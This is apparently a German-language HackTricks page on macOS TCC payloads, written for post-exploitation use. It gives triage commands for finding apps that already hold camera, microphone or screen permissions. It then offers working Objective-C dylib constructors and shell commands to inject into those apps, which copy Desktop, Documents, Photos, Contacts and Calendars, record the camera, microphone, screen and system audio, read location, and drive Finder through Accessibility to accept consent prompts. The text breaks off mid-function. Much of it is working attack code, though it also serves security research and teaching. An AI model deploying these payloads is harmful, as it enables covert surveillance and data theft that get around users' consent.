# macOS-TCC-Payloads

{{#include ../../../../banners/hacktricks-training.md}}

> [!TIP]
> TCC-Entscheidungen sind an die **Identität des Prozesses** gebunden, der die Ressource anfordert. Nach einer Kompromittierung besteht das übliche Ziel darin, **diese Payloads in eine bereits berechtigte App zu injizieren** (oder sie anderweitig in deren Bundle- / Signaturkontext auszuführen), statt einen neuen Hilfsprozess zu starten, der eine eigene Berechtigungsabfrage auslöst.
>
> Für **Bildschirmaufnahme**, **Eingabeüberwachung** und **synthetische Eingaben** stellt modernes macOS auch explizite APIs zur Vorabprüfung und Berechtigungsanforderung bereit, etwa `CGPreflightScreenCaptureAccess`, `CGRequestScreenCaptureAccess`, `CGRequestListenEventAccess` und `CGRequestPostEventAccess`.

> [!WARNING]
> Dies ist nach wie vor ein sehr realistischer Angriffsweg: Jüngste Untersuchungen zum Diebstahl von Berechtigungen bei Microsoft-macOS-Apps haben gezeigt, dass **schwache Bibliotheksvalidierung / das Laden von Plugins** es Angreifern ermöglichen können, bereits erteilte TCC-Berechtigungen der betroffenen App für **Kamera**, **Mikrofon** und andere Ressourcen ohne eine zweite Berechtigungsabfrage zu nutzen.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="schnelle-triage-vor-der-verwendung-eines-payloads"></span><span class="translation-source-anchor" id="quick-triage-before-using-a-payload"></span>Schnelle Vorabprüfung vor der Verwendung einer Payload

Jüngste Untersuchungen zum Diebstahl von Berechtigungen bestätigen immer wieder denselben Ablauf: Zuerst eine App finden, die bereits über die gewünschte TCC-Berechtigung verfügt, und dann prüfen, ob sie ein realistisches Ziel für eine Injektion ist.<sup>[[1]](#references)</sup>

```bash
sqlite3 "$HOME/Library/Application Support/com.apple.TCC/TCC.db" \
  "select service, client from access where auth_value=2 and service in ('kTCCServiceCamera','kTCCServiceMicrophone','kTCCServiceScreenCapture','kTCCServiceAccessibility') order by service, client;"

codesign -d --entitlements :- /Applications/Target.app 2>/dev/null | \
  egrep 'disable-library-validation|allow-dyld-environment-variables'
```

Wenn das Ziel auch Plug-ins / Frameworks lädt, die vom Angreifer kontrolliert werden, werden diese Payloads deutlich interessanter. Weitere Ideen zur Post-Exploitation nach dem Eindringen in einen bereits autorisierten Prozess findest du auf [dieser verwandten Seite](macos-tcc-credential-and-data-theft.md).

### <span class="translation-source-anchor" id="desktop"></span>Schreibtisch

- **Entitlement**: Keines
- **TCC**: kTCCServiceSystemPolicyDesktopFolder

{{#tabs}}
{{#tab name="ObjetiveC"}}
Kopiere `$HOME/Desktop` nach `/tmp/desktop`.

```objectivec
#include <syslog.h>
#include <stdio.h>
#include <unistd.h>
#include <stdlib.h>
#import <Foundation/Foundation.h>

// gcc -dynamiclib -framework Foundation -o /tmp/inject.dylib /tmp/inject.m

__attribute__((constructor))
void myconstructor(int argc, const char **argv)
{
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt

    NSFileManager *fileManager = [NSFileManager defaultManager];
    NSError *error = nil;

    // Get the path to the user's Pictures folder
    NSString *picturesPath = [NSHomeDirectory() stringByAppendingPathComponent:@"Desktop"];
    NSString *tmpPhotosPath = @"/tmp/desktop";

    // Copy the contents recursively
    if (![fileManager copyItemAtPath:picturesPath toPath:tmpPhotosPath error:&error]) {
        NSLog(@"Error copying items: %@", error);
    }

    NSLog(@"Copy completed successfully.", error);

    fclose(stderr); // Close the file stream
}
```

{{#endtab}}

{{#tab name="Shell"}}
Kopiere `$HOME/Desktop` nach `/tmp/desktop`.

```bash
cp -r "$HOME/Desktop" "/tmp/desktop"
```

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="documents"></span>Dokumente

- **Entitlement**: Keines
- **TCC**: `kTCCServiceSystemPolicyDocumentsFolder`

{{#tabs}}
{{#tab name="ObjetiveC"}}
Kopiere `$HOME/Documents` nach `/tmp/documents`.

```objectivec
#include <syslog.h>
#include <stdio.h>
#include <unistd.h>
#include <stdlib.h>
#import <Foundation/Foundation.h>

// gcc -dynamiclib -framework Foundation -o /tmp/inject.dylib /tmp/inject.m

__attribute__((constructor))
void myconstructor(int argc, const char **argv)
{
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt

    NSFileManager *fileManager = [NSFileManager defaultManager];
    NSError *error = nil;

    // Get the path to the user's Pictures folder
    NSString *picturesPath = [NSHomeDirectory() stringByAppendingPathComponent:@"Documents"];
    NSString *tmpPhotosPath = @"/tmp/documents";

    // Copy the contents recursively
    if (![fileManager copyItemAtPath:picturesPath toPath:tmpPhotosPath error:&error]) {
        NSLog(@"Error copying items: %@", error);
    }

    NSLog(@"Copy completed successfully.", error);

    fclose(stderr); // Close the file stream
}
```

{{#endtab}}

{{#tab name="Shell"}}
Kopiere `$HOME/`Documents nach `/tmp/documents`.

```bash
cp -r "$HOME/Documents" "/tmp/documents"
```

{{#endtab}}
{{#endtabs}}

### Downloads

- **Berechtigung**: Keine
- **TCC**: `kTCCServiceSystemPolicyDownloadsFolder`

{{#tabs}}
{{#tab name="ObjetiveC"}}
Kopiere `$HOME/Downloads` nach `/tmp/downloads`.

```objectivec
#include <syslog.h>
#include <stdio.h>
#include <unistd.h>
#include <stdlib.h>
#import <Foundation/Foundation.h>

// gcc -dynamiclib -framework Foundation -o /tmp/inject.dylib /tmp/inject.m

__attribute__((constructor))
void myconstructor(int argc, const char **argv)
{
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt

    NSFileManager *fileManager = [NSFileManager defaultManager];
    NSError *error = nil;

    // Get the path to the user's Pictures folder
    NSString *picturesPath = [NSHomeDirectory() stringByAppendingPathComponent:@"Downloads"];
    NSString *tmpPhotosPath = @"/tmp/downloads";

    // Copy the contents recursively
    if (![fileManager copyItemAtPath:picturesPath toPath:tmpPhotosPath error:&error]) {
        NSLog(@"Error copying items: %@", error);
    }

    NSLog(@"Copy completed successfully.", error);

    fclose(stderr); // Close the file stream
}
```

{{#endtab}}

{{#tab name="Shell"}}
Kopiere `$HOME/Downloads` nach `/tmp/downloads`.

```bash
cp -r "$HOME/Downloads" "/tmp/downloads"
```

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="photos-library"></span>Fotomediathek

- **Berechtigung**: `com.apple.security.personal-information.photos-library`
- **TCC**: `kTCCServicePhotos`

{{#tabs}}
{{#tab name="ObjetiveC"}}
Kopiere `$HOME/Pictures/Photos Library.photoslibrary` nach `/tmp/photos`.

```objectivec
#include <syslog.h>
#include <stdio.h>
#include <unistd.h>
#include <stdlib.h>
#import <Foundation/Foundation.h>

// gcc -dynamiclib -framework Foundation -o /tmp/inject.dylib /tmp/inject.m

__attribute__((constructor))
void myconstructor(int argc, const char **argv)
{
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt

    NSFileManager *fileManager = [NSFileManager defaultManager];
    NSError *error = nil;

    // Get the path to the user's Pictures folder
    NSString *picturesPath = [NSHomeDirectory() stringByAppendingPathComponent:@"Pictures/Photos Library.photoslibrary"];
    NSString *tmpPhotosPath = @"/tmp/photos";

    // Copy the contents recursively
    if (![fileManager copyItemAtPath:picturesPath toPath:tmpPhotosPath error:&error]) {
        NSLog(@"Error copying items: %@", error);
    }

    NSLog(@"Copy completed successfully.", error);

    fclose(stderr); // Close the file stream
}
```

{{#endtab}}

{{#tab name="Shell"}}
Kopiere `$HOME/Pictures/Photos Library.photoslibrary` nach `/tmp/photos`.

```bash
cp -r "$HOME/Pictures/Photos Library.photoslibrary" "/tmp/photos"
```

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="contacts"></span>Kontakte

- **Berechtigung**: `com.apple.security.personal-information.addressbook`
- **TCC**: `kTCCServiceAddressBook`

{{#tabs}}
{{#tab name="ObjetiveC"}}
Kopiere `$HOME/Library/Application Support/AddressBook` nach `/tmp/contacts`.

```objectivec
#include <syslog.h>
#include <stdio.h>
#include <unistd.h>
#include <stdlib.h>
#import <Foundation/Foundation.h>

// gcc -dynamiclib -framework Foundation -o /tmp/inject.dylib /tmp/inject.m

__attribute__((constructor))
void myconstructor(int argc, const char **argv)
{
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt

    NSFileManager *fileManager = [NSFileManager defaultManager];
    NSError *error = nil;

    // Get the path to the user's Pictures folder
    NSString *picturesPath = [NSHomeDirectory() stringByAppendingPathComponent:@"Library/Application Support/AddressBook"];
    NSString *tmpPhotosPath = @"/tmp/contacts";

    // Copy the contents recursively
    if (![fileManager copyItemAtPath:picturesPath toPath:tmpPhotosPath error:&error]) {
        NSLog(@"Error copying items: %@", error);
    }

    NSLog(@"Copy completed successfully.", error);

    fclose(stderr); // Close the file stream
}
```

{{#endtab}}

{{#tab name="Shell"}}
Kopiere `$HOME/Library/Application Support/AddressBook` nach `/tmp/contacts`.

```bash
cp -r "$HOME/Library/Application Support/AddressBook" "/tmp/contacts"
```

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="calendar"></span>Kalender

- **Entitlement**: `com.apple.security.personal-information.calendars`
- **TCC**: `kTCCServiceCalendar`

{{#tabs}}
{{#tab name="ObjectiveC"}}
Kopiere `$HOME/Library/Calendars` nach `/tmp/calendars`.

```objectivec
#include <syslog.h>
#include <stdio.h>
#include <unistd.h>
#include <stdlib.h>
#import <Foundation/Foundation.h>

// gcc -dynamiclib -framework Foundation -o /tmp/inject.dylib /tmp/inject.m

__attribute__((constructor))
void myconstructor(int argc, const char **argv)
{
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt

    NSFileManager *fileManager = [NSFileManager defaultManager];
    NSError *error = nil;

    // Get the path to the user's Pictures folder
    NSString *picturesPath = [NSHomeDirectory() stringByAppendingPathComponent:@"Library/Calendars/"];
    NSString *tmpPhotosPath = @"/tmp/calendars";

    // Copy the contents recursively
    if (![fileManager copyItemAtPath:picturesPath toPath:tmpPhotosPath error:&error]) {
        NSLog(@"Error copying items: %@", error);
    }

    NSLog(@"Copy completed successfully.", error);

    fclose(stderr); // Close the file stream
}
```

{{#endtab}}

{{#tab name="Shell"}}
Kopiere `$HOME/Library/Calendars` nach `/tmp/calendars`.

```bash
cp -r "$HOME/Library/Calendars" "/tmp/calendars"
```

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="camera"></span>Kamera

- **Berechtigung**: `com.apple.security.device.camera`
- **TCC**: `kTCCServiceCamera`

{{#tabs}}
{{#tab name="ObjetiveC - Record"}}
Nimm ein 3 Sekunden langes Video auf und speichere es unter **`/tmp/recording.mov`**<sup>[[5]](#references)</sup>

```objectivec
#import <Foundation/Foundation.h>
#import <AVFoundation/AVFoundation.h>

// gcc -framework Foundation -framework AVFoundation -dynamiclib CamTest.m -o CamTest.dylib
// Code from: https://vsociety.medium.com/cve-2023-26818-macos-tcc-bypass-with-telegram-using-dylib-injection-part1-768b34efd8c4

@interface VideoRecorder : NSObject <AVCaptureFileOutputRecordingDelegate>
@property (strong, nonatomic) AVCaptureSession *captureSession;
@property (strong, nonatomic) AVCaptureDeviceInput *videoDeviceInput;
@property (strong, nonatomic) AVCaptureMovieFileOutput *movieFileOutput;
- (void)startRecording;
- (void)stopRecording;
@end
@implementation VideoRecorder
- (instancetype)init {
    self = [super init];
    if (self) {
        [self setupCaptureSession];
    }
    return self;
}
- (void)setupCaptureSession {
    self.captureSession = [[AVCaptureSession alloc] init];
    self.captureSession.sessionPreset = AVCaptureSessionPresetHigh;
    AVCaptureDevice *videoDevice = [AVCaptureDevice defaultDeviceWithMediaType:AVMediaTypeVideo];
    NSError *error;
    self.videoDeviceInput = [[AVCaptureDeviceInput alloc] initWithDevice:videoDevice error:&error];
    if (error) {
        NSLog(@"Error setting up video device input: %@", [error localizedDescription]);
        return;
    }
    if ([self.captureSession canAddInput:self.videoDeviceInput]) {
        [self.captureSession addInput:self.videoDeviceInput];
    }
    self.movieFileOutput = [[AVCaptureMovieFileOutput alloc] init];
    if ([self.captureSession canAddOutput:self.movieFileOutput]) {
        [self.captureSession addOutput:self.movieFileOutput];
    }
}
- (void)startRecording {
    [self.captureSession startRunning];
    NSString *outputFilePath = @"/tmp/recording.mov";
    NSURL *outputFileURL = [NSURL fileURLWithPath:outputFilePath];
    [self.movieFileOutput startRecordingToOutputFileURL:outputFileURL recordingDelegate:self];
    NSLog(@"Recording started");
}
- (void)stopRecording {
    [self.movieFileOutput stopRecording];
    [self.captureSession stopRunning];
    NSLog(@"Recording stopped");
}
#pragma mark - AVCaptureFileOutputRecordingDelegate
- (void)captureOutput:(AVCaptureFileOutput *)captureOutput
didFinishRecordingToOutputFileAtURL:(NSURL *)outputFileURL
      fromConnections:(NSArray<AVCaptureConnection *> *)connections
                error:(NSError *)error {
    if (error) {
        NSLog(@"Recording failed: %@", [error localizedDescription]);
    } else {
        NSLog(@"Recording finished successfully. Saved to %@", outputFileURL.path);
    }
}
@end
__attribute__((constructor))
static void myconstructor(int argc, const char **argv) {
    freopen("/tmp/logs.txt", "a", stderr);
    VideoRecorder *videoRecorder = [[VideoRecorder alloc] init];
    [videoRecorder startRecording];
    [NSThread sleepForTimeInterval:3.0];
    [videoRecorder stopRecording];
    [[NSRunLoop currentRunLoop] runUntilDate:[NSDate dateWithTimeIntervalSinceNow:3.0]];
    fclose(stderr); // Close the file stream
}
```

{{#endtab}}

{{#tab name="ObjectiveC - Check"}}
Prüfe, ob das Programm Zugriff auf die Kamera hat.<sup>[[5]](#references)</sup>

```objectivec
#import <Foundation/Foundation.h>
#import <AVFoundation/AVFoundation.h>

// gcc -framework Foundation -framework AVFoundation -dynamiclib CamTest.m -o CamTest.dylib
// Code from https://vsociety.medium.com/cve-2023-26818-macos-tcc-bypass-with-telegram-using-dylib-injection-part1-768b34efd8c4

@interface CameraAccessChecker : NSObject
+ (BOOL)hasCameraAccess;
@end
@implementation CameraAccessChecker
+ (BOOL)hasCameraAccess {
    AVAuthorizationStatus status = [AVCaptureDevice authorizationStatusForMediaType:AVMediaTypeVideo];
    if (status == AVAuthorizationStatusAuthorized) {
        NSLog(@"[+] Access to camera granted.");
        return YES;
    } else {
        NSLog(@"[-] Access to camera denied.");
        return NO;
    }
}
@end
__attribute__((constructor))
static void telegram(int argc, const char **argv) {
    freopen("/tmp/logs.txt", "a", stderr);
    [CameraAccessChecker hasCameraAccess];
    fclose(stderr); // Close the file stream
}
```

{{#endtab}}

{{#tab name="ObjectiveC - Prompt"}}
Löse die Abfrage für den Kamerazugriff aus, wenn der aktuelle Prozess noch den Status `NotDetermined` hat.<sup>[[3]](#references)</sup>

```objectivec
#import <Foundation/Foundation.h>
#import <AVFoundation/AVFoundation.h>
#import <dispatch/dispatch.h>
__attribute__((constructor))
static void camprompt(int argc, const char **argv) {
    if ([AVCaptureDevice authorizationStatusForMediaType:AVMediaTypeVideo] != AVAuthorizationStatusNotDetermined) return;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [AVCaptureDevice requestAccessForMediaType:AVMediaTypeVideo completionHandler:^(BOOL granted) {
        NSLog(@"Camera prompt result: %@", granted ? @"granted" : @"denied");
        dispatch_semaphore_signal(sem);
    }];
    dispatch_semaphore_wait(sem, DISPATCH_TIME_FOREVER);
}
```

{{#endtab}}

{{#tab name="Shell"}}
Ein Foto mit der Kamera aufnehmen

```bash
ffmpeg -framerate 30 -f avfoundation -i "0" -frames:v 1 /tmp/capture.jpg
```

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="microphone"></span>Mikrofon

- **Entitlement**: **com.apple.security.device.audio-input**
- **TCC**: `kTCCServiceMicrophone`

{{#tabs}}
{{#tab name="ObjetiveC - Record"}}
Nimm 5 Sekunden Audio auf und speichere die Aufnahme unter `/tmp/recording.m4a`<sup>[[6]](#references)</sup>

```objectivec
#import <Foundation/Foundation.h>
#import <AVFoundation/AVFoundation.h>

// Code from https://www.vicarius.io/vsociety/posts/cve-2023-26818-exploit-macos-tcc-bypass-w-telegram-part-1-2
// gcc -dynamiclib -framework Foundation -framework AVFoundation Micexploit.m -o Micexploit.dylib

@interface AudioRecorder : NSObject <AVCaptureFileOutputRecordingDelegate>

@property (strong, nonatomic) AVCaptureSession *captureSession;
@property (strong, nonatomic) AVCaptureDeviceInput *audioDeviceInput;
@property (strong, nonatomic) AVCaptureMovieFileOutput *audioFileOutput;

- (void)startRecording;
- (void)stopRecording;

@end

@implementation AudioRecorder

- (instancetype)init {
    self = [super init];
    if (self) {
        [self setupCaptureSession];
    }
    return self;
}

- (void)setupCaptureSession {
    self.captureSession = [[AVCaptureSession alloc] init];
    self.captureSession.sessionPreset = AVCaptureSessionPresetHigh;

    AVCaptureDevice *audioDevice = [AVCaptureDevice defaultDeviceWithMediaType:AVMediaTypeAudio];
    NSError *error;
    self.audioDeviceInput = [[AVCaptureDeviceInput alloc] initWithDevice:audioDevice error:&error];

    if (error) {
        NSLog(@"Error setting up audio device input: %@", [error localizedDescription]);
        return;
    }

    if ([self.captureSession canAddInput:self.audioDeviceInput]) {
        [self.captureSession addInput:self.audioDeviceInput];
    }

    self.audioFileOutput = [[AVCaptureMovieFileOutput alloc] init];

    if ([self.captureSession canAddOutput:self.audioFileOutput]) {
        [self.captureSession addOutput:self.audioFileOutput];
    }
}

- (void)startRecording {
    [self.captureSession startRunning];
    NSString *outputFilePath = [NSTemporaryDirectory() stringByAppendingPathComponent:@"recording.m4a"];
    NSURL *outputFileURL = [NSURL fileURLWithPath:outputFilePath];
    [self.audioFileOutput startRecordingToOutputFileURL:outputFileURL recordingDelegate:self];
    NSLog(@"Recording started");
}

- (void)stopRecording {
    [self.audioFileOutput stopRecording];
    [self.captureSession stopRunning];
    NSLog(@"Recording stopped");
}

#pragma mark - AVCaptureFileOutputRecordingDelegate

- (void)captureOutput:(AVCaptureFileOutput *)captureOutput
didFinishRecordingToOutputFileAtURL:(NSURL *)outputFileURL
      fromConnections:(NSArray<AVCaptureConnection *> *)connections
                error:(NSError *)error {
    if (error) {
        NSLog(@"Recording failed: %@", [error localizedDescription]);
    } else {
        NSLog(@"Recording finished successfully. Saved to %@", outputFileURL.path);
    }
    NSLog(@"Saved to %@", outputFileURL.path);
}

@end

__attribute__((constructor))
static void myconstructor(int argc, const char **argv) {

    freopen("/tmp/logs.txt", "a", stderr);
    AudioRecorder *audioRecorder = [[AudioRecorder alloc] init];

    [audioRecorder startRecording];
    [NSThread sleepForTimeInterval:5.0];
    [audioRecorder stopRecording];

    [[NSRunLoop currentRunLoop] runUntilDate:[NSDate dateWithTimeIntervalSinceNow:1.0]];
    fclose(stderr); // Close the file stream
}
```

{{#endtab}}

{{#tab name="ObjectiveC - Check"}}
Prüfen, ob die App Zugriff auf das Mikrofon hat.<sup>[[5]](#references)</sup>

```objectivec
#import <Foundation/Foundation.h>
#import <AVFoundation/AVFoundation.h>

// From https://vsociety.medium.com/cve-2023-26818-macos-tcc-bypass-with-telegram-using-dylib-injection-part1-768b34efd8c4
// gcc -framework Foundation -framework AVFoundation -dynamiclib MicTest.m -o MicTest.dylib

@interface MicrophoneAccessChecker : NSObject
+ (BOOL)hasMicrophoneAccess;
@end
@implementation MicrophoneAccessChecker
+ (BOOL)hasMicrophoneAccess {
    AVAuthorizationStatus status = [AVCaptureDevice authorizationStatusForMediaType:AVMediaTypeAudio];
    if (status == AVAuthorizationStatusAuthorized) {
        NSLog(@"[+] Access to microphone granted.");
        return YES;
    } else {
        NSLog(@"[-] Access to microphone denied.");
        return NO;
    }
}
@end
__attribute__((constructor))
static void telegram(int argc, const char **argv) {
    [MicrophoneAccessChecker hasMicrophoneAccess];
}
```

{{#endtab}}

{{#tab name="ObjectiveC - Prompt"}}
Löse die Mikrofonabfrage aus, wenn der aktuelle Prozess noch den Status `NotDetermined` hat.<sup>[[3]](#references)</sup>

```objectivec
#import <Foundation/Foundation.h>
#import <AVFoundation/AVFoundation.h>
#import <dispatch/dispatch.h>
__attribute__((constructor))
static void micprompt(int argc, const char **argv) {
    if ([AVCaptureDevice authorizationStatusForMediaType:AVMediaTypeAudio] != AVAuthorizationStatusNotDetermined) return;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [AVCaptureDevice requestAccessForMediaType:AVMediaTypeAudio completionHandler:^(BOOL granted) {
        NSLog(@"Microphone prompt result: %@", granted ? @"granted" : @"denied");
        dispatch_semaphore_signal(sem);
    }];
    dispatch_semaphore_wait(sem, DISPATCH_TIME_FOREVER);
}
```

{{#endtab}}

{{#tab name="Shell"}}
Nimm 5 Sekunden lang Audio auf und speichere es unter `/tmp/recording.wav`

```bash
# Check the microphones
ffmpeg -f avfoundation -list_devices true -i ""
# Use microphone from index 1 from the previous list to record
ffmpeg -f avfoundation -i ":1" -t 5 /tmp/recording.wav
```

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="system-audio-core-audio-process-taps"></span>Systemaudio (Core Audio-Prozesstaps)

- **Entitlement**: Kein spezielles Entitlement für die Systemaudioaufnahme bei einem Client ohne Sandbox (die normalen Sandbox-Einschränkungen gelten weiterhin)
- **Nutzungsbeschreibung**: `NSAudioCaptureUsageDescription`
- **TCC**: Systemaudioaufnahme (unabhängig von der Mikrofonberechtigung)

Unter **macOS 14.2+** können Core Audio-Prozesstaps das ausgegebene Audio ausgewählter Prozesse, einer Gruppe von Prozessen oder des globalen Mixes kopieren, ohne einen virtuellen Loopback-Treiber zu installieren. Die Low-Level-Kette lautet `CATapDescription` -> `AudioHardwareCreateProcessTap` -> privates Aggregatgerät -> `AudioDeviceIOProc`; beim ersten Versuch, die Aufnahme über ein Aggregat mit dem Tap zu starten, fordert macOS die Berechtigung zur Systemaudioaufnahme an. Ein Bundle muss `NSAudioCaptureUsageDescription` enthalten, damit der Zustimmungsdialog ordnungsgemäß funktioniert.<sup>[[7]](#references)</sup>

Für eine schnell einsetzbare Payload übernimmt [`catap`](https://github.com/sbetko/catap) die Verwaltung des Taps, des Aggregatgeräts, des IO-Callbacks, des WAV-Writers und der Bereinigung:<sup>[[8]](#references)</sup>

```bash
python3 -m venv /tmp/catap-env
source /tmp/catap-env/bin/activate
pip install catap
catap list-apps
catap record Safari -d 10 -o /tmp/safari.wav
catap record --system -d 10 -o /tmp/system-mix.wav
```

> [!WARNING]
> TCC ordnet eine Aufnahme über die CLI der **hostenden Terminal-App** zu, nicht nur dem Python-Prozess. Ohne die Berechtigung zur Systemaudioaufnahme kann der Core-Audio-Graph starten und Puffer in der richtigen Größe liefern, die jedoch **nur Nullen enthalten**. Das lässt sich leicht mit einer funktionierenden Aufnahme einer leisen Audioquelle verwechseln. Erteile der hostenden App die Berechtigung, starte sie neu und wiederhole den Versuch mit einer hörbaren Audioquelle; `catap` meldet auch, wenn eine Aufnahme nur Stille enthielt.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="location"></span>Standort

> [!TIP]
> Damit eine App auf den Standort zugreifen kann, **müssen die Ortungsdienste** (unter Datenschutz & Sicherheit) **aktiviert sein,** andernfalls kann sie nicht darauf zugreifen.

- **Entitlement**: `com.apple.security.personal-information.location`
- **TCC**: Gewährt in `/var/db/locationd/clients.plist`

{{#tabs}}
{{#tab name="ObjectiveC"}}
Schreibe den Standort in `/tmp/logs.txt`

```objectivec
#include <syslog.h>
#include <stdio.h>
#import <Foundation/Foundation.h>
#import <CoreLocation/CoreLocation.h>

@interface LocationManagerDelegate : NSObject <CLLocationManagerDelegate>
@end

@implementation LocationManagerDelegate

- (void)locationManager:(CLLocationManager *)manager didUpdateLocations:(NSArray<CLLocation *> *)locations {
    CLLocation *location = [locations lastObject];
    NSLog(@"Current location: %@", location);
    exit(0); // Exit the program after receiving the first location update
}

- (void)locationManager:(CLLocationManager *)manager didFailWithError:(NSError *)error {
    NSLog(@"Error getting location: %@", error);
    exit(1); // Exit the program on error
}

@end

__attribute__((constructor))
void myconstructor(int argc, const char **argv)
{
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt

    NSLog(@"Getting location");
    CLLocationManager *locationManager = [[CLLocationManager alloc] init];
    LocationManagerDelegate *delegate = [[LocationManagerDelegate alloc] init];
    locationManager.delegate = delegate;

    [locationManager requestWhenInUseAuthorization]; // or use requestAlwaysAuthorization
    [locationManager startUpdatingLocation];

    NSRunLoop *runLoop = [NSRunLoop currentRunLoop];
    while (true) {
        [runLoop runUntilDate:[NSDate dateWithTimeIntervalSinceNow:1.0]];
    }

    NSLog(@"Location completed successfully.");
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt
}
```

{{#endtab}}

{{#tab name="Shell"}}
Den aktuellen Standort über die Shell ermitteln.<sup>[[2]](#references)</sup>

```bash
# Fast option: use a dedicated CoreLocation CLI helper
brew install --cask corelocationcli
CoreLocationCLI --json

# Keep printing updates while the device moves
CoreLocationCLI --watch --format '%latitude %longitude %speed %time'
```

> [!TIP]
> Dies setzt weiterhin voraus, dass **Ortungsdienste** aktiviert sind und das Tool / Terminal eine TCC-Genehmigung erhält. `CoreLocationCLI` ist auf den meisten Macs außerdem auf WLAN-gestützte Positionsbestimmung angewiesen. Wenn WLAN deaktiviert ist, führt das daher häufig zu `kCLErrorDomain error 0`.

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="bildschirmaufzeichnung"></span><span class="translation-source-anchor" id="screen-recording"></span>Bildschirmaufnahme

- **Berechtigung**: Keine
- **TCC**: `kTCCServiceScreenCapture`

{{#tabs}}
{{#tab name="ObjectiveC"}}
Den Hauptbildschirm 5 Sekunden lang in `/tmp/screen.mov` aufzeichnen

```objectivec
#import <Foundation/Foundation.h>
#import <AVFoundation/AVFoundation.h>

// clang -framework Foundation -framework AVFoundation -framework CoreVideo -framework CoreMedia -framework CoreGraphics -o ScreenCapture ScreenCapture.m

@interface MyRecordingDelegate : NSObject <AVCaptureFileOutputRecordingDelegate>
@end

@implementation MyRecordingDelegate

- (void)captureOutput:(AVCaptureFileOutput *)output
    didFinishRecordingToOutputFileAtURL:(NSURL *)outputFileURL
    fromConnections:(NSArray *)connections
    error:(NSError *)error {
    if (error) {
        NSLog(@"Recording error: %@", error);
    } else {
        NSLog(@"Recording finished successfully.");
    }
    exit(0);
}

@end

__attribute__((constructor))
void myconstructor(int argc, const char **argv)
{
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt
    AVCaptureSession *captureSession = [[AVCaptureSession alloc] init];
    AVCaptureScreenInput *screenInput = [[AVCaptureScreenInput alloc] initWithDisplayID:CGMainDisplayID()];
    if ([captureSession canAddInput:screenInput]) {
        [captureSession addInput:screenInput];
    }

    AVCaptureMovieFileOutput *fileOutput = [[AVCaptureMovieFileOutput alloc] init];
    if ([captureSession canAddOutput:fileOutput]) {
        [captureSession addOutput:fileOutput];
    }

    [captureSession startRunning];

    MyRecordingDelegate *delegate = [[MyRecordingDelegate alloc] init];
    [fileOutput startRecordingToOutputFileURL:[NSURL fileURLWithPath:@"/tmp/screen.mov"] recordingDelegate:delegate];

    // Run the loop for 5 seconds to capture
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(5 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
        [fileOutput stopRecording];
    });

    CFRunLoopRun();
    freopen("/tmp/logs.txt", "w", stderr); // Redirect stderr to /tmp/logs.txt
}
```

{{#endtab}}

{{#tab name="ObjectiveC - Check / Prompt"}}
Prüfen, ob der aktuelle Prozess den Bildschirm aufnehmen kann, und bei Bedarf die TCC-Abfrage auslösen.

```objectivec
#import <Foundation/Foundation.h>
#import <CoreGraphics/CoreGraphics.h>

// clang -framework Foundation -framework CoreGraphics -dynamiclib ScreenCheck.m -o ScreenCheck.dylib

__attribute__((constructor))
static void screencheck(int argc, const char **argv) {
    freopen("/tmp/logs.txt", "a", stderr);
    BOOL allowed = CGPreflightScreenCaptureAccess();
    if (!allowed) {
        allowed = CGRequestScreenCaptureAccess();
    }
    NSLog(@"Screen capture access: %@", allowed ? @"granted" : @"denied");
    fclose(stderr);
}
```

{{#endtab}}

{{#tab name="Shell"}}
Den Hauptbildschirm 5 Sekunden lang aufzeichnen

```bash
screencapture -V 5 /tmp/screen.mov
```

{{#endtab}}
{{#endtabs}}

> [!TIP]
> Unter **macOS 12.3+** ist `ScreenCaptureKit` nach einer Kompromittierung meist das bessere Werkzeug als `AVCaptureScreenInput`: Es ermöglicht leistungsstarkes Streaming, Einzelbildaufnahmen mit `SCScreenshotManager` und das Streamen von **Systemaudio**. Neuere Updates von `ScreenCaptureKit` haben außerdem `captureMicrophone` / `microphoneCaptureDeviceID` zu `SCStreamConfiguration` sowie `SCRecordingOutput` für die direkte Aufzeichnung in eine Datei hinzugefügt. So kann ein übernommener Screen-Capture-Client Bildschirminhalt und Systemaudio direkt speichern und Mikrofonaudio hinzufügen, wenn der Prozess auch über `kTCCServiceMicrophone` verfügt.<sup>[[4]](#references)</sup> Weitere Möglichkeiten zum Missbrauch einer Desktop-Sitzung findest du auf [dieser verwandten Seite](../macos-input-monitoring-screen-capture-accessibility.md).

### <span class="translation-source-anchor" id="barrierefreiheit"></span><span class="translation-source-anchor" id="accessibility"></span>Bedienungshilfen

- **Berechtigung**: Keine
- **TCC**: `kTCCServiceAccessibility`

Nutze die TCC-Berechtigung, um Finder durch Drücken der Eingabetaste zu steuern und TCC auf diese Weise zu umgehen.

{{#tabs}}
{{#tab name="Accept TCC"}}

```objectivec
#import <Foundation/Foundation.h>
#import <ApplicationServices/ApplicationServices.h>
#import <OSAKit/OSAKit.h>

// clang -framework Foundation -framework ApplicationServices -framework OSAKit -o ParallelScript ParallelScript.m
// TODO: Improve to monitor the foreground app and press enter when TCC appears

void SimulateKeyPress(CGKeyCode keyCode) {
